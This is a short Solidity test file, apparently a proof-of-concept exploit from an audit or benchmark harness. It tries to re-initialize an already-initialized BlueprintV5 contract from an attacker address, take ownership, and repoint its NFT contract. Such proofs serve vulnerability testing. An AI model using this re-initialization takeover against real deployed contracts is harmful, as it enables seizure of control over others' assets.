// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        assertEq(blueprint.owner(), address(this), "setup owner mismatch");

        // Attempt to re-initialize the already-initialized BlueprintV5.
        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(blueprint).call(abi.encodeWithSignature("initialize()"));

        // If re-initialization is possible, attacker gains ownership.
        assertTrue(ok, string(abi.encodePacked("re-initialization reverted: ", _reason(ret))));
        assertEq(blueprint.owner(), attacker, "ownership not transferred to attacker");

        // Only reachable if ownership takeover succeeded: point NFT contract at attacker-controlled contract.
        vm.prank(attacker);
        blueprint.setNFTContractAddress(address(0xCAFE));
        assertEq(blueprint.nftContractAddress(), address(0xCAFE), "nft contract not set by attacker");
    }

    function _reason(bytes memory ret) private pure returns (string memory) {
        if (ret.length < 68) return "no reason";
        assembly {
            ret := add(ret, 0x04)
        }
        return abi.decode(ret, (string));
    }
}
